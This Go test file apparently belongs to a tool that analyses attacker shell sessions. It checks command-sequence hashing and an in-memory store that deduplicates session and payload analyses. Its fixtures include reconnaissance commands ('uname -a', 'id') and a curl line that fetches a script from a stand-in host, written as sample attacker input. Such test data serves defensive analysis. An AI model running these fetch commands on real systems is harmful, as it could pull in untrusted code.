package pipeline

import (
	"context"
	"encoding/json"
	"testing"
)

func TestNormalizedCommandSequenceHash(t *testing.T) {
	seqA := []string{"  uname   -a ; ", "", "curl -s http://example.invalid/x.sh"}
	seqB := []string{"uname -a", "curl   -s   http://example.invalid/x.sh;"}
	seqC := []string{"curl -s http://example.invalid/x.sh", "uname -a"}

	if NormalizedCommandSequenceHash(seqA) != NormalizedCommandSequenceHash(seqB) {
		t.Fatal("equivalent normalized command sequences should produce the same hash")
	}
	if NormalizedCommandSequenceHash(seqA) == NormalizedCommandSequenceHash(seqC) {
		t.Fatal("reordered command sequences must produce different hashes")
	}
}

func TestMemoryDedupStoreSessionAndPayload(t *testing.T) {
	ctx := context.Background()
	store := NewMemoryDedupStore()

	hash := NormalizedCommandSequenceHash([]string{"uname -a", "id"})
	dup, err := store.IsDuplicate(ctx, hash)
	if err != nil || dup {
		t.Fatalf("IsDuplicate before store = (%v, %v), want (false, nil)", dup, err)
	}

	err = store.StoreSession(ctx, hash, CachedSessionAnalysis{
		CanonicalSessionID: "sess-1",
		LinkedSessions:     []string{"sess-1"},
		AnalysisJSON:       json.RawMessage(`{"intent":"reconnaissance"}`),
	})
	if err != nil {
		t.Fatalf("StoreSession: %v", err)
	}

	dup, err = store.IsDuplicate(ctx, hash)
	if err != nil || !dup {
		t.Fatalf("IsDuplicate after store = (%v, %v), want (true, nil)", dup, err)
	}

	if err := store.LinkSession(ctx, hash, "sess-2"); err != nil {
		t.Fatalf("LinkSession: %v", err)
	}
	got, ok, err := store.LookupSession(ctx, hash)
	if err != nil || !ok {
		t.Fatalf("LookupSession = (%v, %v, %v)", got, ok, err)
	}
	if len(got.LinkedSessions) != 2 || got.LinkedSessions[1] != "sess-2" {
		t.Errorf("unexpected LinkedSessions: %v", got.LinkedSessions)
	}

	sha := "abcdef123456"
	if err := store.StorePayload(ctx, CachedPayloadAnalysis{
		SHA256:         sha,
		SeenInSessions: []string{"sess-1"},
		AnalysisJSON:   json.RawMessage(`{"format":"bash"}`),
	}); err != nil {
		t.Fatalf("StorePayload: %v", err)
	}
	if err := store.LinkPayloadSession(ctx, "ABCDEF123456", "sess-2"); err != nil {
		t.Fatalf("LinkPayloadSession: %v", err)
	}
	p, ok, err := store.LookupPayload(ctx, sha)
	if err != nil || !ok {
		t.Fatalf("LookupPayload = (%v, %v, %v)", p, ok, err)
	}
	if len(p.SeenInSessions) != 2 {
		t.Errorf("unexpected SeenInSessions: %v", p.SeenInSessions)
	}
}
